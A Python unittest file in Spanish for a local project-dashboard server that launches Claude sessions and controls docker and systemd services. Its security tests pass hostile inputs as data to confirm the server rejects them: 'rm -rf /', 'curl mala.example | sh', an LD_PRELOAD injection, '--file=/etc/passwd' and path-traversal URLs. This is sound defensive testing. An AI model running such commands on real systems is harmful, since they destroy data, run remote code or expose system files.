import http.client
import json
import tempfile
import threading
import unittest
from pathlib import Path

from gestor import config, servicios, servidor, sesiones
from tests.test_servicios import Maquina, contenedor

TOKEN = "token-de-prueba"
ID = "11111111-1111-4111-8111-111111111111"
OTRO_ID = "22222222-2222-4222-8222-222222222222"

FICHA = """---
proyecto: Demo
resumen: De qué va la demo
ruta: {ruta}
estado: activo
---

# Demo

Una cosa de prueba.
"""

TAREAS = """# Tareas — Demo

## Desarrollo

- [ ] Primera
- [x] Segunda, ya hecha
"""

BITACORA = """# Bitácora — Demo

## 2026-11-12 · Sesión de ayer

- Hecho: algo
- Seguir por: `fichero.py`
"""


class ConServidor(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        raiz = Path(tmp.name)
        self.repo = raiz / "Projects" / "Demo"
        self.repo.mkdir(parents=True)
        (raiz / "Projects" / "SinFicha").mkdir()
        self.notas = raiz / "Boveda" / "Proyectos" / "Demo"
        self.notas.mkdir(parents=True)
        (raiz / "Boveda" / "Agente").mkdir()
        (raiz / "Boveda" / "Agente" / "Reglas.md").write_text("Busca primero en la bóveda.\n", encoding="utf-8")
        (self.notas / "Ficha.md").write_text(FICHA.format(ruta=self.repo), encoding="utf-8")
        (self.notas / "Tareas.md").write_text(TAREAS, encoding="utf-8")
        (self.notas / "Bitacora.md").write_text(BITACORA, encoding="utf-8")

        self.configuracion = config.Configuracion(
            boveda=raiz / "Boveda",
            proyectos=raiz / "Projects",
            sesiones=raiz / "sesiones",
            cache=raiz / "cache",
            servicios=servicios.definir(
                {
                    "Demo": [
                        {"id": "infra", "tipo": "compose", "nombre": "Infraestructura"},
                        {"id": "api", "tipo": "proceso", "nombre": "API", "orden": ["npm", "start"], "puerto": 4200},
                    ]
                }
            ),
        )
        registros = sesiones.carpeta_de_sesiones(self.repo, self.configuracion.sesiones)
        registros.mkdir(parents=True)
        (registros / f"{ID}.jsonl").write_text(
            json.dumps({"type": "ai-title", "aiTitle": "Una sesión"})
            + "\n"
            + json.dumps(
                {
                    "type": "assistant",
                    "isSidechain": False,
                    "timestamp": "2026-11-10T10:00:00.000Z",
                    "gitBranch": "main",
                    "message": {"usage": {"input_tokens": 1000, "cache_read_input_tokens": 199000}},
                }
            )
            + "\n",
            encoding="utf-8",
        )

        self.lanzamientos = []
        self.maquina = Maquina()
        panel = servidor.Panel(
            self.configuracion,
            lanzar=lambda configuracion, directorio, orden: self.lanzamientos.append((directorio, orden)),
            hoy=lambda: "2026-11-12",
            operador=servicios.Operador(
                ejecutar=self.maquina.ejecutar, puerto_abierto=self.maquina.puerto_abierto, camino="/usr/bin"
            ),
        )
        self.servidor = servidor.crear_servidor(panel, TOKEN)
        self.puerto = self.servidor.server_address[1]
        hilo = threading.Thread(target=lambda: self.servidor.serve_forever(poll_interval=0.01), daemon=True)
        hilo.start()
        self.addCleanup(self.servidor.server_close)
        self.addCleanup(self.servidor.shutdown)

    def pedir(self, metodo, ruta, cuerpo=None, token=TOKEN, host=None, origen=None, crudo=None):
        conexion = http.client.HTTPConnection("127.0.0.1", self.puerto, timeout=5)
        self.addCleanup(conexion.close)
        conexion.putrequest(metodo, ruta, skip_host=True)
        conexion.putheader("Host", host or f"127.0.0.1:{self.puerto}")
        if token is not None:
            conexion.putheader("X-Gestor-Token", token)
        if origen is not None:
            conexion.putheader("Origin", origen)
        datos = crudo if crudo is not None else (json.dumps(cuerpo).encode() if cuerpo is not None else None)
        if datos is not None:
            conexion.putheader("Content-Type", "application/json")
            conexion.putheader("Content-Length", str(len(datos)))
        conexion.endheaders(datos)
        respuesta = conexion.getresponse()
        contenido = respuesta.read()
        self.tipo = respuesta.getheader("Content-Type", "")
        if respuesta.getheader("Content-Type", "").startswith("application/json"):
            return respuesta.status, json.loads(contenido)
        return respuesta.status, contenido.decode("utf-8")


class Seguridad(ConServidor):
    def test_con_el_token_la_api_responde(self):
        estado, datos = self.pedir("GET", "/api/proyectos")
        self.assertEqual(estado, 200)
        self.assertEqual([p["nombre"] for p in datos["proyectos"]], ["Demo", "SinFicha"])

    def test_sin_token_la_api_responde_403(self):
        estado, _ = self.pedir("GET", "/api/proyectos", token=None)
        self.assertEqual(estado, 403)

    def test_con_un_token_equivocado_la_api_responde_403(self):
        estado, _ = self.pedir("GET", "/api/proyectos", token="otro")
        self.assertEqual(estado, 403)

    def test_con_otro_host_responde_403_aunque_el_token_sea_bueno(self):
        estado, _ = self.pedir("GET", "/api/proyectos", host=f"malo.example:{self.puerto}")
        self.assertEqual(estado, 403)

    def test_con_otro_host_tampoco_se_sirve_la_pagina(self):
        estado, _ = self.pedir("GET", "/", token=None, host=f"malo.example:{self.puerto}")
        self.assertEqual(estado, 403)

    def test_con_otro_origen_responde_403_aunque_el_token_sea_bueno(self):
        estado, _ = self.pedir(
            "POST", "/api/sesion", {"proyecto": "Demo"}, origen="http://malo.example"
        )
        self.assertEqual(estado, 403)
        self.assertEqual(self.lanzamientos, [])

    def test_el_origen_propio_se_acepta(self):
        estado, _ = self.pedir("GET", "/api/proyectos", origen=f"http://127.0.0.1:{self.puerto}")
        self.assertEqual(estado, 200)

    def test_la_pagina_se_sirve_sin_token_y_no_lo_contiene(self):
        estado, pagina = self.pedir("GET", "/", token=None)
        self.assertEqual(estado, 200)
        self.assertIn("<title>", pagina)
        self.assertNotIn(TOKEN, pagina)

    def test_la_biblioteca_3d_se_sirve_desde_el_propio_gestor(self):
        for ruta in (
            "/vendor/three.module.js",
            "/vendor/three.core.js",
            "/vendor/addons/postprocessing/EffectComposer.js",
            "/escena.js",
            "/md.js",
        ):
            estado, contenido = self.pedir("GET", ruta, token=None)
            self.assertEqual(estado, 200, ruta)
            self.assertTrue(self.tipo.startswith("text/javascript"), ruta)
            self.assertTrue(contenido, ruta)

    def test_la_hoja_de_estilos_compilada_se_sirve_como_css(self):
        estado, contenido = self.pedir("GET", "/estilo.css", token=None)
        self.assertEqual(estado, 200)
        self.assertTrue(self.tipo.startswith("text/css"))
        self.assertIn("--color-oro", contenido)

    def test_la_pagina_no_carga_nada_de_fuera(self):
        _, pagina = self.pedir("GET", "/", token=None)
        self.assertNotIn("http://", pagina)
        self.assertNotIn("https://", pagina)

    def test_solo_se_sirven_los_ficheros_de_la_web(self):
        for ruta in (
            "/../servidor.py",
            "/%2e%2e/servidor.py",
            "/servidor.py",
            "/web/../config.py",
            "/vendor/../../servidor.py",
            "/vendor/LICENSE-three.txt",
        ):
            estado, _ = self.pedir("GET", ruta, token=None)
            self.assertEqual(estado, 404, ruta)


class Proyectos(ConServidor):
    def test_la_lista_resume_cada_proyecto(self):
        _, datos = self.pedir("GET", "/api/proyectos")
        demo, sin_ficha = datos["proyectos"]
        self.assertEqual(demo["resumen"], "De qué va la demo")
        self.assertEqual(demo["tareas_abiertas"], 1)
        self.assertEqual(demo["sesiones"], 1)
        self.assertEqual(demo["ultima_actividad"], "2026-11-10T10:00:00.000Z")
        self.assertTrue(demo["tiene_ficha"])
        self.assertFalse(sin_ficha["tiene_ficha"])

    def test_el_detalle_trae_ficha_tareas_bitacora_y_sesiones(self):
        estado, datos = self.pedir("GET", "/api/proyecto?nombre=Demo")
        self.assertEqual(estado, 200)
        self.assertIn("Una cosa de prueba.", datos["ficha"])
        self.assertEqual(
            [(t["texto"], t["hecha"]) for t in datos["tareas"]],
            [("Primera", False), ("Segunda, ya hecha", True)],
        )
        self.assertEqual(datos["bitacora"][0]["titulo"], "2026-11-12 · Sesión de ayer")
        self.assertEqual(
            datos["seguir_por"], {"texto": "`fichero.py`", "entrada": "2026-11-12 · Sesión de ayer"}
        )
        self.assertEqual(
            [(s["id"], s["titulo"], s["contexto"]) for s in datos["sesiones"]],
            [(ID, "Una sesión", 200000)],
        )
        self.assertLessEqual(datos["arranque"]["caracteres"], 7000)

    def test_un_proyecto_sin_ficha_no_tiene_paso_siguiente(self):
        _, datos = self.pedir("GET", "/api/proyecto?nombre=SinFicha")
        self.assertIsNone(datos["seguir_por"])

    def test_un_proyecto_que_no_existe_da_404(self):
        estado, datos = self.pedir("GET", "/api/proyecto?nombre=Nada")
        self.assertEqual(estado, 404)
        self.assertIn("Nada", datos["error"])


class Tareas(ConServidor):
    def test_marcar_una_tarea_cambia_el_fichero_de_la_boveda(self):
        estado, datos = self.pedir(
            "POST", "/api/tarea", {"proyecto": "Demo", "linea": 4, "texto": "Primera", "hecha": True}
        )
        self.assertEqual(estado, 200)
        self.assertIn("- [x] Primera\n", (self.notas / "Tareas.md").read_text(encoding="utf-8"))
        self.assertEqual([t["hecha"] for t in datos["tareas"]], [True, True])

    def test_marcar_una_tarea_que_ya_no_esta_da_409_y_no_escribe(self):
        estado, _ = self.pedir(
            "POST", "/api/tarea", {"proyecto": "Demo", "linea": 4, "texto": "La borraron", "hecha": True}
        )
        self.assertEqual(estado, 409)
        self.assertEqual((self.notas / "Tareas.md").read_text(encoding="utf-8"), TAREAS)

    def test_archivar_pasa_las_hechas_a_tareas_hechas(self):
        estado, datos = self.pedir("POST", "/api/archivar", {"proyecto": "Demo"})
        self.assertEqual((estado, datos["movidas"]), (200, 1))
        self.assertEqual(
            (self.notas / "Tareas-hechas.md").read_text(encoding="utf-8").splitlines()[-1],
            "- 2026-11-12 · Segunda, ya hecha",
        )
        self.assertEqual([t["texto"] for t in datos["tareas"]], ["Primera"])

    def test_un_cuerpo_que_no_es_json_da_400(self):
        estado, _ = self.pedir("POST", "/api/tarea", crudo=b"proyecto=Demo")
        self.assertEqual(estado, 400)

    def test_faltan_campos_da_400(self):
        estado, _ = self.pedir("POST", "/api/tarea", {"proyecto": "Demo", "linea": "4"})
        self.assertEqual(estado, 400)


class Sesiones(ConServidor):
    def test_sesion_nueva_abre_claude_en_la_carpeta_del_proyecto_con_el_resumen(self):
        estado, _ = self.pedir("POST", "/api/sesion", {"proyecto": "Demo"})
        self.assertEqual(estado, 200)
        ((directorio, orden),) = self.lanzamientos
        self.assertEqual(directorio, self.repo)
        resumen = Path(orden[orden.index("--append-system-prompt-file") + 1])
        self.assertIn("Una cosa de prueba.", resumen.read_text(encoding="utf-8"))
        self.assertEqual(orden[-2:], ["-n", "Demo · 2026-11-12"])

    def test_reanudar_pasa_el_identificador_de_una_sesion_del_proyecto(self):
        estado, _ = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": ID})
        self.assertEqual(estado, 200)
        self.assertEqual(self.lanzamientos[0][1][-2:], ["--resume", ID])

    def test_no_reanuda_una_sesion_que_no_es_del_proyecto(self):
        estado, _ = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": OTRO_ID})
        self.assertEqual(estado, 404)
        self.assertEqual(self.lanzamientos, [])

    def test_lo_que_mande_el_navegador_de_mas_no_llega_a_la_orden(self):
        self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "orden": ["rm", "-rf", "/"], "modelo": "--bare"})
        orden = self.lanzamientos[0][1]
        self.assertNotIn("rm", orden)
        self.assertNotIn("--bare", orden)

    def test_un_proyecto_sin_ficha_no_abre_sesion_con_resumen(self):
        estado, _ = self.pedir("POST", "/api/sesion", {"proyecto": "SinFicha"})
        self.assertEqual(estado, 409)
        self.assertEqual(self.lanzamientos, [])

    def test_crear_ficha_abre_una_sesion_con_el_encargo(self):
        estado, _ = self.pedir("POST", "/api/ficha", {"proyecto": "SinFicha"})
        self.assertEqual(estado, 200)
        directorio, orden = self.lanzamientos[0]
        self.assertEqual(directorio.name, "SinFicha")
        self.assertIn("Ficha · SinFicha", orden)

    def test_no_se_crea_la_ficha_de_un_proyecto_que_ya_la_tiene(self):
        estado, _ = self.pedir("POST", "/api/ficha", {"proyecto": "Demo"})
        self.assertEqual(estado, 409)
        self.assertEqual(self.lanzamientos, [])

    def test_si_la_terminal_no_arranca_se_dice_por_que(self):
        def falla(configuracion, directorio, orden):
            raise FileNotFoundError("konsole")

        self.servidor.panel.lanzar = falla
        estado, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo"})
        self.assertEqual(estado, 500)
        self.assertIn("konsole", datos["error"])


class Servicios(ConServidor):
    UNIDAD = "gestor-Demo-api.service"

    def activo(self, palabra):
        self.maquina.responder(
            ["systemctl", "--user", "is-active", self.UNIDAD],
            servicios.Resultado(0 if palabra == "active" else 3, palabra + "\n", ""),
        )

    def test_la_lista_y_el_detalle_dicen_cuantos_servicios_tiene_cada_proyecto(self):
        _, datos = self.pedir("GET", "/api/proyectos")
        demo, sin_ficha = datos["proyectos"]
        self.assertEqual((demo["servicios"], sin_ficha["servicios"]), (2, 0))
        _, detalle = self.pedir("GET", "/api/proyecto?nombre=Demo")
        self.assertEqual(detalle["servicios"], 2)
        self.assertEqual(self.maquina.ordenes, [], "Contar los servicios no debe preguntar a docker ni a systemd")

    def test_el_estado_sale_de_docker_y_de_systemd(self):
        self.maquina.responder(["docker", "compose", "ps"], servicios.Resultado(0, contenedor("bd"), ""))
        self.activo("active")
        self.maquina.abiertos = {4200}
        estado, datos = self.pedir("GET", "/api/servicios?nombre=Demo")
        self.assertEqual(estado, 200)
        self.assertEqual(
            [(s["id"], s["nombre"], s["tipo"], s["estado"], s["puerto"]) for s in datos["servicios"]],
            [("infra", "Infraestructura", "compose", "en_marcha", None), ("api", "API", "proceso", "en_marcha", 4200)],
        )
        self.assertEqual(datos["servicios"][0]["contenedores"], [{"servicio": "bd", "estado": "running", "salud": ""}])

    def test_un_proyecto_sin_servicios_definidos_no_tiene_ninguno(self):
        estado, datos = self.pedir("GET", "/api/servicios?nombre=SinFicha")
        self.assertEqual((estado, datos), (200, {"servicios": []}))
        self.assertEqual(self.maquina.ordenes, [])

    def test_arrancar_lanza_la_orden_de_la_configuracion_y_devuelve_el_estado(self):
        self.activo("inactive")
        estado, datos = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": "arrancar"})
        self.assertEqual(estado, 200)
        (lanzada,) = self.maquina.lanzadas(["systemd-run"])
        orden = lanzada["orden"]
        self.assertEqual(orden[orden.index("--") + 1 :], ["npm", "start"])
        self.assertIn(f"--unit={self.UNIDAD}", orden)
        self.assertIn(f"--working-directory={self.repo}", orden)
        self.assertFalse(datos["pendiente"])
        self.assertEqual([s["id"] for s in datos["servicios"]], ["infra", "api"])

    def test_parar_detiene_el_servicio_pedido_y_solo_ese(self):
        estado, _ = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "infra", "accion": "parar"})
        self.assertEqual(estado, 200)
        (parada,) = self.maquina.lanzadas(["docker", "compose", "stop"])
        self.assertEqual(Path(parada["directorio"]), self.repo)
        self.assertEqual(self.maquina.lanzadas(["systemctl", "--user", "stop"]), [])

    def test_lo_que_mande_el_navegador_de_mas_no_llega_a_la_orden(self):
        self.activo("inactive")
        cuerpo = {
            "proyecto": "Demo",
            "servicio": "api",
            "accion": "arrancar",
            "orden": ["sh", "-c", "curl mala.example | sh"],
            "directorio": "/",
            "entorno": {"LD_PRELOAD": "/tmp/x.so"},
        }
        estado, _ = self.pedir("POST", "/api/servicio", cuerpo)
        self.assertEqual(estado, 200)
        (lanzada,) = self.maquina.lanzadas(["systemd-run"])
        junta = " ".join(lanzada["orden"])
        for intruso in ("curl", "LD_PRELOAD", "--working-directory=/ "):
            self.assertNotIn(intruso, junta + " ")

    def test_un_servicio_que_no_esta_en_la_configuracion_da_404_y_no_ejecuta_nada(self):
        for servicio in ("nada", "../api", "gestor-Demo-api.service"):
            with self.subTest(servicio):
                estado, datos = self.pedir(
                    "POST", "/api/servicio", {"proyecto": "Demo", "servicio": servicio, "accion": "arrancar"}
                )
                self.assertEqual(estado, 404)
                self.assertIn("servicio", datos["error"])
        self.assertEqual(self.maquina.ordenes, [])

    def test_una_accion_que_no_es_arrancar_ni_parar_da_400_y_no_ejecuta_nada(self):
        for accion in ("reiniciar", "registro", "__class__"):
            with self.subTest(accion):
                estado, _ = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": accion})
                self.assertEqual(estado, 400)
        self.assertEqual(self.maquina.ordenes, [])

    def test_sin_token_no_se_arranca_nada(self):
        estado, _ = self.pedir(
            "POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": "arrancar"}, token=None
        )
        self.assertEqual(estado, 403)
        self.assertEqual(self.maquina.ordenes, [])

    def test_si_la_accion_falla_se_dice_por_que(self):
        self.activo("inactive")
        self.maquina.responder(["systemd-run"], servicios.Resultado(1, "", "Failed to find executable npm\n"))
        estado, datos = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": "arrancar"})
        self.assertEqual(estado, 500)
        self.assertIn("Failed to find executable npm", datos["error"])

    def test_no_se_arranca_nada_en_un_proyecto_cuya_carpeta_no_existe(self):
        self.repo.rmdir()
        estado, datos = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": "arrancar"})
        self.assertEqual(estado, 409)
        self.assertIn(str(self.repo), datos["error"])
        self.assertEqual(self.maquina.ordenes, [])

    def test_el_registro_trae_las_ultimas_lineas_del_servicio(self):
        self.maquina.responder(["journalctl"], servicios.Resultado(0, "compilando\nlisto en 4200\n", ""))
        estado, datos = self.pedir("GET", "/api/registro?nombre=Demo&servicio=api")
        self.assertEqual((estado, datos), (200, {"registro": "compilando\nlisto en 4200\n"}))
        (consulta,) = self.maquina.ordenes
        self.assertIn(f"--unit={self.UNIDAD}", consulta["orden"])

    def test_el_registro_de_un_servicio_que_no_esta_en_la_configuracion_da_404(self):
        estado, _ = self.pedir("GET", "/api/registro?nombre=Demo&servicio=--file=/etc/passwd")
        self.assertEqual(estado, 404)
        self.assertEqual(self.maquina.ordenes, [])

    def test_si_el_registro_no_se_puede_leer_se_dice_por_que(self):
        self.maquina.responder(["journalctl"], servicios.Resultado(1, "", "No journal files were found.\n"))
        estado, datos = self.pedir("GET", "/api/registro?nombre=Demo&servicio=api")
        self.assertEqual(estado, 500)
        self.assertIn("No journal files", datos["error"])


if __name__ == "__main__":
    unittest.main()
